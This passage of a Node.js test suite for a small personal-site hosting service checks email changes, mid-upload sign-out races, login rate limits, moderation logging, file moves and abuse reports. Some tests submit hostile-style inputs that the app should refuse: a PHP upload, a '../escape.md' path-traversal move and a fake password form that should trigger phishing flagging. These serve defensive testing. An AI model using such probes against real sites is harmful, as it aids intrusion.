  assert.deepEqual(Object.fromEntries(files.map((f) => [f.name, f.data.toString()])), { 'index.html': '<h1>home</h1>', 'pics/dog.gif': 'GIF89a' });
  assert.equal((await req('get', '/dashboard/download')).status, 302); // logged out: to the login page
});

test('changing email waits for the new address to confirm, and tells the old one', async () => {
  const m = await member('mover', 'mover@example.com');
  const change = (body) => req('post', '/account/email').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, ...body });
  assert.match((await change({ email: 'new@example.com', password: 'wrongpassword' })).text, /password is wrong/);
  assert.match((await change({ email: 'boss@example.com', password: 'longpassword1' })).text, /already has a site/);
  assert.match((await change({ email: 'not-an-email', password: 'longpassword1' })).text, /does not look right/);

  const sent = mail.length;
  assert.equal((await change({ email: 'New@Example.com', password: 'longpassword1' })).status, 302);
  assert.ok(mail.slice(sent).some((s) => s.includes('to=mover@example.com') && s.includes('being changed')));
  assert.equal(db.prepare('SELECT email FROM users WHERE username = ?').get('mover').email, 'mover@example.com'); // not yet

  const token = lastLink('account/email/confirm');
  assert.match((await req('get', `/account/email/confirm?token=${token}`)).text, /Your email is now <b>new@example\.com<\/b>/);
  assert.equal(db.prepare('SELECT email, new_email FROM users WHERE username = ?').get('mover').email, 'new@example.com');
  assert.match((await req('get', `/account/email/confirm?token=${token}`)).text, /no longer valid/); // one use only
  // the new address now works for password reset
  await req('post', '/forgot').type('form').send({ email: 'new@example.com' });
  assert.ok(mail.at(-1).includes('to=new@example.com'));
});

test('an email taken while waiting for confirmation is not handed over', async () => {
  const m = await member('slowpoke');
  await req('post', '/account/email').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, email: 'race@example.com', password: 'longpassword1' });
  const token = lastLink('account/email/confirm');
  await member('quick', 'race@example.com');
  assert.match((await req('get', `/account/email/confirm?token=${token}`)).text, /Nothing was changed/);
});

test('new sites stay off the public lists until edited and a day old', async () => {
  const m = await member('newbie');
  const inLists = async () => {
    const browse = (await req('get', '/browse')).text;
    const home = (await req('get', '/')).text;
    return { browse: browse.includes('/site/newbie'), home: home.includes('/site/newbie') };
  };
  assert.deepEqual(await inLists(), { browse: false, home: false });
  assert.match((await req('get', '/dashboard').set('Cookie', m.cookie)).text, /only after your first edit and once it is 24 hours old/);
  // its address and profile work from the start
  assert.equal((await req('get', '/', 'newbie.pad.test')).status, 200);
  assert.equal((await req('get', '/site/newbie')).status, 200);

  await upload(m, 'index.html', '<h1>mine now</h1>');
  assert.deepEqual(await inLists(), { browse: false, home: false }); // edited, but brand new

  makeListed('newbie');
  assert.deepEqual(await inLists(), { browse: true, home: true });
  assert.doesNotMatch((await req('get', '/dashboard').set('Cookie', m.cookie)).text, /only after your first edit/);

  // old but never edited: still off the lists, and the webring skips it
  await member('idle');
  db.prepare('UPDATE users SET created_at = ? WHERE username = ?').run(Date.now() - 25 * 3600000, 'idle');
  assert.equal((await req('get', '/browse')).text.includes('/site/idle'), false);
  for (let i = 0; i < 10; i++) assert.doesNotMatch((await req('get', '/webring/random')).headers.location, /idle|quick|slowpoke/);
  assert.equal((await req('get', '/webring/next?from=newbie')).headers.location.includes('idle'), false);
});

test('the drag-and-drop uploader gets JSON back', async () => {
  const m = await member('dropper');
  const res = await req('post', '/dashboard/upload').set('Cookie', m.cookie).set('Accept', 'application/json')
    .field('_csrf', m.csrf).field('dir', 'pics').attach('files', Buffer.from('GIF89a'), 'a.gif').attach('files', Buffer.from('<?php'), 'b.php');
  assert.equal(res.status, 200);
  assert.deepEqual(res.body, { saved: 1, skipped: ['b.php (name or file type not allowed)'] });
  assert.equal((await req('get', '/pics/a.gif', 'dropper.pad.test')).status, 200);
  const bad = await req('post', '/dashboard/upload').set('Cookie', m.cookie).set('Accept', 'application/json')
    .field('_csrf', 'wrong').attach('files', Buffer.from('x'), 'c.txt');
  assert.equal(bad.status, 403);
  assert.ok(bad.body.error);
  // results come back through the dashboard's ?ok= and ?err=
  const dash = await req('get', '/dashboard?dir=pics&ok=Uploaded%201%20file.&err=Skipped%3A%20b.php.').set('Cookie', m.cookie);
  assert.match(dash.text, /Uploaded 1 file\./);
  assert.match(dash.text, /Skipped: b\.php\./);
});

// sends a multipart upload in two halves, running `between` once the server has started on it
async function slowUpload(m, url, field, name, content, between, auth = { Cookie: m.cookie }) {
  const server = app.listen(0, '127.0.0.1');
  await new Promise((r) => server.once('listening', r));
  const b = 'slowboundary';
  const head = `--${b}\r\nContent-Disposition: form-data; name="_csrf"\r\n\r\n${m.csrf}\r\n--${b}\r\nContent-Disposition: form-data; name="${field}"; filename="${name}"\r\nContent-Type: application/octet-stream\r\n\r\n`;
  // the first byte of the file goes with the headers: the parser opens the file only once it sees some of it
  const first = Buffer.concat([Buffer.from(head), content.subarray(0, 1)]);
  const tail = Buffer.concat([content.subarray(1), Buffer.from(`\r\n--${b}--\r\n`)]);
  try {
    return await new Promise((resolve, reject) => {
      const r = require('http').request({ port: server.address().port, host: '127.0.0.1', method: 'POST', path: url, headers: {
        Host: 'pad.test', ...auth, 'X-Forwarded-For': ip(), 'Content-Type': `multipart/form-data; boundary=${b}`, 'Content-Length': first.length + tail.length,
      } }, (res) => { res.resume(); res.on('end', () => resolve(res)); });
      r.on('error', reject);
      r.write(first);
      // multer only opens its temp file once auth has let the request through, so wait for that file
      // before pulling the rug: anything sooner would be turned away by auth, not by the check under test
      const tmp = path.join(process.env.DATA_DIR, 'tmp');
      const before = new Set(fs.readdirSync(tmp));
      const started = Date.now();
      const poll = setInterval(() => {
        if (!fs.readdirSync(tmp).some((f) => !before.has(f))) {
          if (Date.now() - started > 5000) { clearInterval(poll); r.destroy(new Error('the server never started on the upload')); }
          return;
        }
        clearInterval(poll);
        between();
        r.end(tail);
      }, 10);
    });
  } finally {
    server.close();
  }
}

// one slow-body race per route family shows the wiring; the rules themselves are in test/sessions.test.js
test('an upload still arriving when the member is signed out writes nothing, from the dashboard or the API', async () => {
  const m = await member('latecomer');
  const signOut = () => db.prepare("DELETE FROM sessions WHERE user_id = (SELECT id FROM users WHERE username = 'latecomer')").run();
  const up = await slowUpload(m, '/dashboard/upload', 'files', 'late.html', Buffer.from('late'), signOut);
  assert.equal(up.statusCode, 302);
  assert.equal(up.headers.location, '/login');
  assert.equal(fs.existsSync(path.join(process.env.DATA_DIR, 'sites/latecomer/late.html')), false);

  // the API: a new key made meanwhile stops the write
  const m2 = await member('lateapi');
  db.prepare('UPDATE users SET api_key = ? WHERE username = ?').run(U.sha('pp_late'), 'lateapi');
  const newKey = () => db.prepare('UPDATE users SET api_key = ? WHERE username = ?').run(U.sha('pp_newer'), 'lateapi');
  const api = await slowUpload(m2, '/api/upload', 'files', 'late.html', Buffer.from('late'), newKey, { Authorization: 'Bearer pp_late' });
  assert.equal(api.statusCode, 403);
  assert.equal(fs.existsSync(path.join(process.env.DATA_DIR, 'sites/lateapi/late.html')), false);

  // an import: the Site deleted meanwhile
  const m3 = await member('latezip');
  const zip = await makeZip([['late.html', 'late']]);
  const del = () => db.prepare("DELETE FROM users WHERE username = 'latezip'").run();
  const im = await slowUpload(m3, '/dashboard/import', 'zip', 'site.zip', zip, del);
  assert.equal(im.statusCode, 302);
  assert.equal(fs.existsSync(path.join(process.env.DATA_DIR, 'sites/latezip/late.html')), false);
});

// a form post whose body arrives after `between` runs, once the server has read the session from the headers
async function slowForm(m, url, fields, between) {
  const server = app.listen(0, '127.0.0.1');
  await new Promise((r) => server.once('listening', r));
  let seen = null;
  server.once('request', (r) => { seen = r; });
  const body = Buffer.from(new URLSearchParams({ _csrf: m.csrf, ...fields }).toString());
  try {
    return await new Promise((resolve, reject) => {
      const r = require('http').request({ port: server.address().port, host: '127.0.0.1', method: 'POST', path: url, headers: {
        Host: 'pad.test', Cookie: m.cookie, 'X-Forwarded-For': ip(), 'Content-Type': 'application/x-www-form-urlencoded', 'Content-Length': body.length,
      } }, (res) => { res.resume(); res.on('end', () => resolve(res)); });
      r.on('error', reject);
      r.write(body.subarray(0, 1));
      // ending the session any sooner would be caught by auth, not by the check under test
      const started = Date.now();
      const poll = setInterval(() => {
        if (!seen?.ctx?.user) {
          if (Date.now() - started > 5000) { clearInterval(poll); r.destroy(new Error('the server never read the session')); }
          return;
        }
        clearInterval(poll);
        between();
        r.end(body.subarray(1));
      }, 10);
    });
  } finally {
    server.close();
  }
}

test('a dashboard form still arriving when the member is signed out writes nothing', async () => {
  const m = await member('slowsave');
  const signOut = () => db.prepare("DELETE FROM sessions WHERE user_id = (SELECT id FROM users WHERE username = 'slowsave')").run();
  const save = await slowForm(m, '/dashboard/save', { path: 'late.html', content: 'late' }, signOut);
  assert.equal(save.statusCode, 302);
  assert.equal(save.headers.location, '/login');
  assert.equal(fs.existsSync(path.join(process.env.DATA_DIR, 'sites/slowsave/late.html')), false);

  // the social forms too: a follow still arriving after "log out everywhere" makes no follow
  await member('slowtarget');
  const fan = await member('slowfan');
  const out = () => db.prepare("DELETE FROM sessions WHERE user_id = (SELECT id FROM users WHERE username = 'slowfan')").run();
  const follow = await slowForm(fan, '/follow', { site: 'slowtarget' }, out);
  assert.equal(follow.headers.location, '/login');
  assert.equal(db.prepare("SELECT COUNT(*) n FROM follows WHERE follower_id = (SELECT id FROM users WHERE username = 'slowfan')").get().n, 0);
});

test('log in with the site name or the email address', async () => {
  await member('twoways', 'TwoWays@Example.com');
  const login = (username, password = 'longpassword1') => req('post', '/login').type('form').send({ username, password });
  assert.equal((await login('twoways')).status, 302);
  assert.equal((await login('twoways@example.com')).status, 302);
  assert.equal((await login(' TWOWAYS@example.com ')).status, 302);
  const wrong = await login('twoways@example.com', 'wrongpassword');
  assert.equal(wrong.status, 401);
  assert.match(wrong.text, /Wrong site name, email or password/);
  assert.equal((await login('nobody@example.com')).status, 401);
});

test('wrong passwords count against the account whether typed as site name or email', async () => {
  await member('guessme');
  // each request comes from a new IP, so only the per-account limit can stop the eleventh
  const login = (username) => req('post', '/login').type('form').send({ username, password: 'wrongpassword' });
  for (let i = 0; i < 10; i++) assert.equal((await login(i % 2 ? 'guessme' : 'guessme@example.com')).status, 401);
  assert.equal((await login('guessme')).status, 429);
  assert.equal((await login('guessme@example.com')).status, 429);
});

test('default 404 and 410 pages link to the report form', async () => {
  await member('reportme');
  const nf = await req('get', '/missing.html', 'reportme.pad.test');
  assert.equal(nf.status, 404);
  assert.match(nf.text, /href="http:\/\/pad\.test\/report\?site=reportme"/);
  db.prepare("UPDATE users SET banned = 1 WHERE username = 'reportme'").run();
  const gone = await req('get', '/', 'reportme.pad.test');
  assert.equal(gone.status, 410);
  assert.match(gone.text, /report\?site=reportme/);
});

test('/healthz checks the database and fails under 5% free disk', async () => {
  const realStatfs = fs.statfsSync;
  const disk = (bavail) => { fs.statfsSync = () => ({ bavail, blocks: 1000 }); };
  try {
    // it reads the data folder's disk, not the sites folder's (which may be a mount reporting unlimited space)
    const asked = [];
    fs.statfsSync = (p) => { asked.push(p); return { bavail: 50, blocks: 1000 }; };
    await req('get', '/healthz');
    assert.deepEqual(asked, [process.env.DATA_DIR]);
    disk(50); // exactly 5% free
    let res = await req('get', '/healthz');
    assert.equal(res.status, 200);
    assert.deepEqual(res.body, { ok: true, db: true, disk: true });
    // by any name that isn't a member site, e.g. localhost from inside the container
    assert.equal((await req('get', '/healthz', 'localhost')).status, 200);
    assert.equal((await req('get', '/', 'localhost')).status, 404);
    disk(49);
    res = await req('get', '/healthz');
    assert.equal(res.status, 503);
    assert.deepEqual(res.body, { ok: false, db: true, disk: false });
    fs.statfsSync = () => { throw new Error('EIO'); };
    assert.equal((await req('get', '/healthz')).body.disk, false);
  } finally {
    fs.statfsSync = realStatfs;
  }
});

test('admin actions land in the moderation log', async () => {
  // boss@example.com already has a site from the admin test above; log in as it
  const login = await req('post', '/login').type('form').send({ username: 'boss@example.com', password: 'longpassword1' });
  const cookie = login.headers['set-cookie'][0].split(';')[0];
  const csrf = (await req('get', '/admin').set('Cookie', cookie)).text.match(/name="_csrf" value="([^"]+)"/)[1];
  const logged = await member('logged');
  makeListed('logged');
  db.prepare("INSERT INTO reports (site, site_id, reason, details, created_at) VALUES ('logged', (SELECT id FROM users WHERE username = 'logged'), 'Spam', 'buy pills', ?)").run(Date.now());
  const rid = db.prepare("SELECT id FROM reports WHERE site = 'logged'").get().id;
  const post = (url, body) => req('post', url).set('Cookie', cookie).type('form').send({ _csrf: csrf, ...body });
  // the browser asks for the takedown reason too; Restore and Delete skip that check
  const adminPage = (await req('get', '/admin?site=logged').set('Cookie', cookie)).text;
  assert.match(adminPage, /<input type="text" id="breason" name="reason" maxlength="200" required>/);
  assert.match(adminPage, /<button name="action" value="unban" formnovalidate>Restore<\/button>/);
  assert.match(adminPage, /<button name="action" value="delete" class="danger" formnovalidate>/);
  await post('/admin/report-close', { id: rid });
  for (const reason of [undefined, '', ' \t ', [' ', ' ']]) {
    const refused = await post('/admin/ban', { site: 'logged', action: 'ban', reason });
    assert.match(refused.text, /Give a reason/, `takedown reason: ${JSON.stringify(reason)}`);
    assert.equal((await req('get', '/', 'logged.pad.test')).status, 200);
    assert.equal((await req('get', '/dashboard').set('Cookie', logged.cookie)).status, 200);
  }
  await post('/admin/ban', { site: 'logged', action: 'ban', reason: 'spam pages' });
  // Taking the Site down ended the member's session. Sign back in to check their notice.
  const back = await req('post', '/login').type('form').send({ username: 'logged', password: 'longpassword1' });
  logged.cookie = back.headers['set-cookie'][0].split(';')[0];
  const dash = await req('get', '/dashboard').set('Cookie', logged.cookie);
  assert.match(dash.text, /This site was taken down by a moderator: spam pages/);
  logged.csrf = dash.text.match(/name="_csrf" value="([^"]+)"/)[1];
  for (const action of [undefined, '', 'unknown', ['delete', 'unban']]) {
    await post('/admin/ban', { site: 'logged', action });
    assert.equal((await req('get', '/', 'logged.pad.test')).status, 410, `restore action: ${JSON.stringify(action)}`);
  }
  await post('/admin/ban', { site: 'logged', action: 'unban' });
  // a moderator hide: off listings and noindex, reachable by address, and the member's own toggle cannot undo it
  assert.match((await req('get', '/browse')).text, /logged/);
  assert.match((await post('/admin/hide', { site: 'logged', action: 'hide' })).text, /Give a reason/);
  assert.match((await post('/admin/hide', { site: 'logged', action: 'hide', reason: 'gray-area game embed' })).text, /hidden from browsing/);
  assert.doesNotMatch((await req('get', '/browse')).text, /logged/);
  assert.doesNotMatch((await req('get', '/sitemap.xml')).text, /logged/);
  const pad = await req('get', '/', 'logged.pad.test');
  assert.equal(pad.status, 200);
  assert.equal(pad.headers['x-robots-tag'], 'noindex');
  // the member's toggle never lifts a moderator hide, and the reply says the hide still holds
  const memberToggle = async (hidden) => decodeURIComponent((await req('post', '/dashboard/hidden').set('Cookie', logged.cookie).type('form').send({ _csrf: logged.csrf, hidden })).headers.location);
  assert.match(await memberToggle('0'), /Your site is still hidden from browsing by a moderator\./);
  assert.doesNotMatch((await req('get', '/browse')).text, /logged/);
  assert.match((await req('get', '/dashboard').set('Cookie', logged.cookie)).text, /A moderator hid your site from browsing: gray-area game embed/);
  // the moderator lifts while the member still hides: the reply must not claim it is listed
  assert.match(await memberToggle('1'), /Your site is hidden from browsing\./);
  const modUnhideWhileMemberHides = (await post('/admin/hide', { site: 'logged', action: 'unhide' })).text;
  assert.match(modUnhideWhileMemberHides, /logged is no longer hidden by a moderator, but the member still has it hidden from browsing\./);
  assert.doesNotMatch(modUnhideWhileMemberHides, /back in the listings/);
  assert.doesNotMatch((await req('get', '/browse')).text, /logged/);
  // with the member's own hide lifted too, the site is back in the listings
  assert.match(await memberToggle('0'), /Your site is back in the listings\./);
  assert.match((await req('get', '/browse')).text, /logged/);
  // the moderator hides and lifts again while the member shows it: the plain case says back in the listings
  assert.match((await post('/admin/hide', { site: 'logged', action: 'hide', reason: 'gray-area game embed' })).text, /hidden from browsing/);
  assert.match((await post('/admin/hide', { site: 'logged', action: 'unhide' })).text, /logged is back in the listings\./);

  assert.match((await req('get', '/browse')).text, /logged/);
  assert.equal((await req('get', '/', 'logged.pad.test')).headers['x-robots-tag'], undefined);
  db.prepare("UPDATE users SET stripe_customer_id = 'cus_logged' WHERE username = 'logged'").run();
  const file = path.join(require('../src/sitefiles').siteDir('logged'), 'index.html');
  const stripeBefore = stripeCalls.length;
  const deletion = { site: 'logged', action: 'delete', reason: 'repeat spam' };
  for (const confirmation of [undefined, 'another-site']) {
    const refused = await post('/admin/ban', { ...deletion, confirmation });
    assert.match(refused.text, /Type the site name/, `delete confirmation: ${JSON.stringify(confirmation)}`);
    assert.equal(stripeCalls.length, stripeBefore);
    assert.equal((await req('get', '/', 'logged.pad.test')).status, 200);
    assert.ok(fs.existsSync(file));
  }
  assert.match((await post('/admin/ban', { ...deletion, confirmation: ' LOGGED ' })).text, /Deleted logged and all its files/);
  assert.equal((await req('get', '/', 'logged.pad.test')).status, 404);
  assert.ok(!fs.existsSync(file));
  assert.ok(stripeCalls.slice(stripeBefore).some((call) => call.customer === 'cus_logged'));
  const rows = db.prepare("SELECT admin, action, detail FROM admin_log WHERE site = 'logged' ORDER BY id").all();
  assert.deepEqual(rows.map((r) => [r.admin, r.action]), [['boss', 'close report'], ['boss', 'take down'], ['boss', 'restore'], ['boss', 'hide'], ['boss', 'unhide'], ['boss', 'hide'], ['boss', 'unhide'], ['boss', 'delete']]);
  assert.equal(rows[0].detail, 'Spam: buy pills');
  assert.equal(rows[1].detail, 'spam pages');
  assert.equal(rows[3].detail, 'gray-area game embed');
  const page = await req('get', '/admin').set('Cookie', cookie);
  assert.match(page.text, /Moderation log/);
  assert.match(page.text, /repeat spam/);
});

test('admin finds members by name, email or signup IP, and shows signups per day', async () => {
  const login = await req('post', '/login').type('form').send({ username: 'boss@example.com', password: 'longpassword1' });
  const cookie = login.headers['set-cookie'][0].split(';')[0];
  await member('findme');
  await member('iptwo');
  db.prepare("UPDATE users SET signup_ip = '203.0.113.9' WHERE username IN ('findme', 'iptwo')").run();
  const find = async (q) => (await req('get', `/admin?q=${encodeURIComponent(q)}`).set('Cookie', cookie)).text;
  for (const q of ['FINDM', 'findme@', '203.0.113.9']) assert.match(await find(q), />findme<\/a>/, q);
  assert.doesNotMatch(await find('203.0.113'), /203\.0\.113\.9/); // IPs match whole, not in part
  assert.match(await find('100%'), /No members found/);
  assert.match(await find('findme'), /1 other account from this IP/); // same-IP accounts are flagged, not blocked
  // 14 whole UTC days including today: a signup at midnight 13 days ago counts, one a millisecond earlier does not
  const start = new Date().setUTCHours(0, 0, 0, 0) - 13 * 86400000;
  const day = (t) => new Date(t).toISOString().slice(0, 10);
  const ins = db.prepare("INSERT INTO users (username, email, pw_hash, created_at, updated_at) VALUES (?, ?, 'x', ?, ?)");
  ins.run('oldest', 'oldest@example.com', start, start);
  ins.run('tooold', 'tooold@example.com', start - 1, start - 1);
  const page = (await req('get', '/admin').set('Cookie', cookie)).text;
  assert.match(page, new RegExp(`<td>${day(Date.now())}</td><td class="num">\\d+</td>`));
  assert.match(page, new RegExp(`<td>${day(start)}</td><td class="num">1</td>`));
  assert.doesNotMatch(page, new RegExp(`<td>${day(start - 1)}</td>`));
});

test('admin tables fold to fit their boxes, keep actions beside the site name and right-align number headings', async () => {
  const { cookie } = await member('foldboss', 'fold@example.com'); // an admin made at signup: logging in again would trip the login limit
  await member('foldme');
  db.prepare("INSERT INTO reports (site, site_id, reason, details, reporter_email, ip, created_at) VALUES ('foldme', (SELECT id FROM users WHERE username = 'foldme'), 'Spam', 'buy pills', 'who@example.com', '203.0.113.5', ?)").run(Date.now());
  db.prepare("INSERT INTO admin_log (admin, action, site, detail, created_at) VALUES ('boss', 'hide', 'foldme', 'odd page', ?)").run(Date.now());
  const page = (await req('get', '/admin').set('Cookie', cookie)).text;
  const section = (title) => page.split(`<h2>${title}`)[1].split('</section>')[0];
  const reports = section('Open reports');
  assert.match(reports, /<table class="fit">/);
  // site name, act and close share the first cell, so they stay together when the row wraps
  assert.match(reports, /<td><a href="[^"]*" target="_blank">foldme<\/a> <span class="acts"><a href="\/admin\?site=foldme#act">act<\/a><form class="inline" method="post" action="\/admin\/report-close">/);
  assert.match(reports, /Spam<br>buy pills/);
  assert.match(reports, /<small>who@example\.com<br>203\.0\.113\.5<\/small>/);
  const log = section('Moderation log');
  assert.match(log, /<table class="fit">/);
  assert.match(log, /foldme<\/td>.*hide<br><small>odd page<\/small>.*boss/s);
  assert.doesNotMatch(page, /class="scroll"><table/);
  assert.match(section('Signups per day'), /<th class="num">Signups<\/th>/);
});

test('admin counts link to the open reports and to the banned members', async () => {
  const { cookie } = await member('banboss', 'ban@example.com');
  await member('goodpup');
  await member('badpup');
  db.prepare("UPDATE users SET banned = 1 WHERE username = 'badpup'").run();
  const page = (await req('get', '/admin').set('Cookie', cookie)).text;
  assert.match(page, /<section class="box" id="reports">/);
  assert.match(page, /<a href="#reports">Open reports<\/a>/);
  assert.match(page, /<a href="\/admin\?banned=1#members">Banned<\/a>/);
  assert.match(page, /id="members"/);
  const banned = (await req('get', '/admin?banned=1').set('Cookie', cookie)).text;
  assert.match(banned, /Banned members/);
  assert.match(banned, />badpup<\/a>/);
  assert.doesNotMatch(banned, />goodpup<\/a>/);
  // a name search narrows within the banned ones
  assert.match((await req('get', '/admin?banned=1&q=zzz').set('Cookie', cookie)).text, /No members found/);
});

test('rename and move files and folders', async () => {
  const m = await member('shuffler');
  const dir = path.join(process.env.DATA_DIR, 'sites', 'shuffler');
  const move = (from, to) => req('post', '/dashboard/move').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, from, to });
  fs.mkdirSync(path.join(dir, 'pics', 'old'), { recursive: true });
  fs.writeFileSync(path.join(dir, 'pics', 'cat.png'), 'png');
  fs.writeFileSync(path.join(dir, 'pics', 'old', 'dog.png'), 'png');
  fs.writeFileSync(path.join(dir, 'notes.txt'), 'hello');

  assert.equal((await req('get', '/dashboard/move?path=pics').set('Cookie', m.cookie)).status, 200);
  // rename a file
  let res = await move('notes.txt', 'about/notes.md');
  assert.equal(res.status, 302);
  assert.equal(fs.readFileSync(path.join(dir, 'about', 'notes.md'), 'utf8'), 'hello');
  assert.ok(!fs.existsSync(path.join(dir, 'notes.txt')));
  // move a folder with everything in it
  res = await move('pics', 'media/pics');
  assert.equal(res.status, 302);
  assert.ok(fs.existsSync(path.join(dir, 'media', 'pics', 'old', 'dog.png')));
  assert.ok(!fs.existsSync(path.join(dir, 'pics')));
  // a backslash path lands in its folder, and the dashboard opens there
  res = await move('about/notes.md', 'about\\notes2.md');
  assert.equal(res.headers.location, `/dashboard?dir=about&ok=${encodeURIComponent('Moved about/notes.md to about/notes2.md.')}`);
  await move('about/notes2.md', 'about/notes.md');
  // refusals
  assert.match((await move('media/pics', 'media/pics/inner')).text, /cannot go inside itself/);
  assert.match((await move('about/notes.md', 'index.html')).text, /already there/);
  assert.match((await move('about/notes.md', '../escape.md')).text, /Use a path like/);
  assert.match((await move('about/notes.md', 'notes.php')).text, /Use a path like/);
  assert.match((await move('media', 'a/b/c/d')).text, /more than 6 folders deep/);
  assert.equal((await move('', 'whole-site')).status, 302); // the site root itself never moves
  assert.ok(fs.existsSync(path.join(dir, 'index.html')));
  // a text file renamed into a page gets the phishing check
  fs.writeFileSync(path.join(dir, 'login.txt'), '<form><input type="password"></form>');
  await move('login.txt', 'login.html');
  assert.equal(db.prepare("SELECT COUNT(*) n FROM reports WHERE site = 'shuffler' AND reason = 'Auto-flag'").get().n, 1);
});

test('screenshot worker API needs its token, stores only JPEGs, and clears the dirty flag', async () => {
  const dog = await member('shotdog');
  // make shotdog the oldest dirty site so /internal/shots/next picks it
  db.prepare('UPDATE users SET shot_dirty = 1, updated_at = 1000 WHERE username = ?').run('shotdog');
  assert.equal((await req('get', '/internal/shots/next')).status, 403);
  assert.equal((await req('get', '/internal/shots/next').set('x-shot-token', 'wrong')).status, 403);
  const next = await req('get', '/internal/shots/next').set('x-shot-token', 'test-shot-token');
  assert.deepEqual(next.body, { name: 'shotdog', url: 'http://shotdog.pad.test/' });
  // a non-JPEG body clears the flag without storing a file
  const bad = await req('post', '/internal/shots/shotdog').set('x-shot-token', 'test-shot-token').set('Content-Type', 'application/octet-stream').send(Buffer.alloc(200, 1));
  assert.equal(bad.status, 204);
  assert.equal(db.prepare('SELECT shot_dirty FROM users WHERE username = ?').get('shotdog').shot_dirty, 0);
  assert.equal((await req('get', '/shots/shotdog.jpg')).status, 404);
  // a real JPEG (magic bytes) is stored and served
  db.prepare('UPDATE users SET shot_dirty = 1, updated_at = 1000 WHERE username = ?').run('shotdog');
  const jpg = Buffer.concat([Buffer.from([0xff, 0xd8, 0xff, 0xe0]), Buffer.alloc(200, 7)]);
  assert.equal((await req('post', '/internal/shots/shotdog').set('x-shot-token', 'test-shot-token').set('Content-Type', 'application/octet-stream').send(jpg)).status, 204);
  assert.equal((await req('get', '/shots/shotdog.jpg')).status, 200);
  // link previews use the screenshot unless the page names its own image; the member's bytes are otherwise untouched
  await upload(dog, 'index.html', '<html><head lang="x"><title>caf\xe9</title></head></html>');
  await upload(dog, 'own.html', '<head><meta property="og:image" content="http://x/me.png"></head>');
  const home = await req('get', '/', 'shotdog.pad.test').buffer(true).parse((r, cb) => { const b = []; r.on('data', (c) => b.push(c)); r.on('end', () => cb(null, Buffer.concat(b))); });
  assert.deepEqual(home.body, Buffer.from('<html><head lang="x"><meta property="og:image" content="http://pad.test/shots/shotdog.jpg"><title>caf\xe9</title></head></html>'));
  assert.equal((await req('get', '/', 'shotdog.pad.test').set('If-None-Match', home.headers.etag)).status, 304);
  assert.doesNotMatch((await req('get', '/own', 'shotdog.pad.test')).text, /shots/);
  await upload(dog, 'old.html', '<head><!-- <meta property="og:image" content="x.png"> --></head>');
  assert.match((await req('get', '/old', 'shotdog.pad.test')).text, /shots\/shotdog\.jpg/);
  // and sites without a favicon get ours
  const icon = await req('get', '/favicon.ico', 'shotdog.pad.test');
  assert.equal(icon.status, 200);
  assert.match(icon.headers['content-type'], /svg/);
});

test('two signups racing for one name: one wins, the other is told it is taken, and the app survives', async () => {
  const realFetch = globalThis.fetch;
  process.env.TURNSTILE_SECRET_KEY = 'test-secret';
  // a slow verdict, like the real Cloudflare call, is what opens the race window
  globalThis.fetch = async () => { await new Promise((r) => setTimeout(r, 150)); return { json: async () => ({ success: true }) }; };
  try {
    const form = (email) => req('post', '/signup').type('form').send({ username: 'racer', email, password: 'longpassword1', agree: '1', 'cf-turnstile-response': 'tok' });
    const [a, b] = await Promise.all([form('racer-a@example.com'), form('racer-b@example.com')]);
    assert.equal([a.text, b.text].filter((t) => t.includes('Check your email')).length, 1);
    const conflict = [a, b].find(({ text }) => text.includes('That site name is taken'));
    assert.equal(conflict?.status, 400);
    assertSignupField(conflict, 'username', 'username-hint');
    assert.equal(db.prepare("SELECT COUNT(*) n FROM users WHERE username = 'racer'").get().n, 1);
  } finally {
    globalThis.fetch = realFetch;
    delete process.env.TURNSTILE_SECRET_KEY;
  }
});

test('account deletion password guesses are rate limited', async () => {
  const m = await member('careful');
  const del = () => req('post', '/dashboard/delete-account').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, password: 'wrongpassword' });
  for (let i = 0; i < 5; i++) assert.match((await del()).text, /Wrong password/);
  const sixth = await del();
  assert.equal(sixth.status, 429);
  assert.match(sixth.text, /Too many attempts/);
  assert.ok(db.prepare("SELECT 1 FROM users WHERE username = 'careful'").get()); // still there
});

test('visitors can sign a guestbook and the entry shows', async () => {
  await member('hostdog');
  const post = await req('post', '/_hw/guestbook', 'hostdog.pad.test').type('form').send({ name: 'Visitor', message: 'nice pad!' });
  assert.equal(post.status, 302);
  const page = await req('get', '/_hw/guestbook', 'hostdog.pad.test');
  assert.match(page.text, /Visitor/);
  assert.match(page.text, /nice pad!/);
  const empty = await req('post', '/_hw/guestbook', 'hostdog.pad.test').type('form').send({ name: 'Visitor', message: ' ' });
  assert.equal(empty.status, 400);
  assert.match(empty.text, /Name and message are both required/);
});

test('site file cap: new files stop at the cap, replacements still work, deletes free slots', async () => {
  const m = await member('filecap');
  const dir = path.join(process.env.DATA_DIR, 'sites', 'filecap');
  for (let i = 0; i < 2000; i++) fs.writeFileSync(path.join(dir, `f${i}.txt`), 'x'); // seed to the cap on disk; 2,000 real uploads would take all day
  app.forgetUsage('filecap'); // the app keeps each site's usage, and these files arrived without it seeing
  const res = await upload(m, 'one-more.txt', 'x');
  assert.match(res.text, /too many files: 2000 max/);
  const rep = await upload(m, 'f0.txt', 'y'); // overwriting a file that is already there is not a new file
  assert.doesNotMatch(rep.text, /too many files/);
  assert.equal(fs.readFileSync(path.join(dir, 'f0.txt'), 'utf8'), 'y');
  for (const f of ['f1.txt', 'f2.txt']) // the folder also holds the starter page, so free two slots
    await req('post', '/dashboard/delete').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, path: f });
  const again = await upload(m, 'one-more.txt', 'x');
  assert.doesNotMatch(again.text, /too many files/);
  assert.ok(fs.existsSync(path.join(dir, 'one-more.txt')));
});

test('a visitor reports a site: it lands in the queue, and bad reports are refused', async () => {
  await member('naughty');
  const sent = await req('post', '/report').type('form').send({ site: 'https://naughty.pad.test/page.html', reason: 'Spam', details: 'sells pills', email: 'me@example.com' });
  assert.match(sent.text, /Report sent/);
  const row = db.prepare("SELECT * FROM reports WHERE site = 'naughty' AND reason = 'Spam'").get();
  assert.equal(row.details, 'sells pills');
  assert.equal(row.status, 'open');
  assert.match(mail.at(-1), /report: naughty/); // the abuse inbox hears about it
  assert.equal((await req('post', '/report').type('form').send({ site: 'nobody-here', details: 'x' })).status, 400);
  assert.equal((await req('post', '/report').type('form').send({ site: 'naughty', details: '' })).status, 400);
  const before = db.prepare('SELECT COUNT(*) n FROM reports').get().n;
  await req('post', '/report').type('form').send({ site: 'naughty', details: 'bot', website: 'http://spam' }); // honeypot
